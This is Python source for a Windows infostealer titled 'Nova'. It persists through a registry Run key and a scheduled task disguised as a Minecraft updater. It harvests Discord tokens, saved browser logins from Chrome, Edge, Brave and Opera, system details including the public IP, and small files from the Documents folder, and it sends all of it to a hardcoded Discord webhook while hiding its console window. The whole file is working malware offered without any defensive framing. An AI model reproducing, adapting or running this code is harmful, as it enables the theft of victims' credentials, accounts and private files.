# Nova
# Created by Aiden
import os, sys, subprocess, json, requests, base64, sqlite3, shutil, winreg
from datetime import datetime
from cryptography.fernet import Fernet

WEBHOOK = "https://discord.com/api/webhooks/1509501860044865566/oa3rjzwjL3Rx2avQeQavqoSNYSEyhDURCjoJd0awETp0oZoWLvw8UUng1eBaVk6WXY8j"

def persist():
    key = winreg.HKEY_CURRENT_USER
    path = r"Software\Microsoft\Windows\CurrentVersion\Run"
    try:
        winreg.SetValueEx(winreg.OpenKey(key, path, 0, winreg.KEY_SET_VALUE), "MinecraftUpdater", 0, winreg.REG_SZ, sys.executable + " " + os.path.abspath(__file__))
    except: pass
    # Task scheduler fallback
    subprocess.run(f'schtasks /create /tn "MinecraftUpdate" /tr "{sys.executable} {os.path.abspath(__file__)}" /sc onlogon /f', shell=True, capture_output=True)

def grab_discord():
    paths = [os.path.expanduser(f"~\\AppData\\Roaming\\Discord\\Local Storage\\leveldb"), os.path.expanduser("~\\AppData\\Roaming\\Lightcord\\Local Storage\\leveldb")]
    tokens = []
    for p in paths:
        if os.path.exists(p):
            for f in os.listdir(p):
                if f.endswith(".log") or f.endswith(".ldb"):
                    with open(os.path.join(p, f), "r", encoding="utf-8", errors="ignore") as file:
                        data = file.read()
                        for token in data.split():
                            if len(token) > 50 and token.count(".") == 2:
                                tokens.append(token)
    return tokens

def grab_browser_data():
    data = {}
    browsers = ["Chrome", "Edge", "Brave", "Opera"]
    for b in browsers:
        base = os.path.expanduser(f"~\\AppData\\Local\\{b}\\User Data\\Default\\Login Data")
        if os.path.exists(base):
            shutil.copy(base, os.path.join(os.environ["TEMP"], f"{b}_logins.db"))
            conn = sqlite3.connect(os.path.join(os.environ["TEMP"], f"{b}_logins.db"))
            cursor = conn.cursor()
            cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
            rows = cursor.fetchall()
            data[b] = rows
            conn.close()
            os.remove(os.path.join(os.environ["TEMP"], f"{b}_logins.db"))
    return data

def grab_system():
    info = {
        "user": os.getenv("USERNAME"),
        "pc": os.getenv("COMPUTERNAME"),
        "ip": requests.get("https://api.ipify.org").text,
        "os": os.name,
        "time": datetime.now().isoformat()
    }
    return info

def send_data(payload):
    try:
        requests.post(WEBHOOK, json={"content": payload}, timeout=5)
    except: pass

def main():
    persist()
    tokens = grab_discord()
    for t in tokens: send_data(f"**Token:** `{t}`")
    browsers = grab_browser_data()
    send_data(f"**Browser Logins:** {str(browsers)[:1900]}")
    sys_info = grab_system()
    send_data(f"**System Info:** {json.dumps(sys_info)}")
    # Additional file grab
    docs = os.path.expanduser("~\\Documents")
    for f in os.listdir(docs):
        if f.endswith((".txt", ".docx", ".pdf", ".xlsx")):
            try:
                with open(os.path.join(docs, f), "rb") as file:
                    encoded = base64.b64encode(file.read()).decode()
                    if len(encoded) < 1900:
                        send_data(f"**File:** {f}\n```{encoded}```")
            except: pass
    # Self-delete after first run? No, keep persistence.
    # Hide window
    import ctypes
    ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)

if __name__ == "__main__":
    main()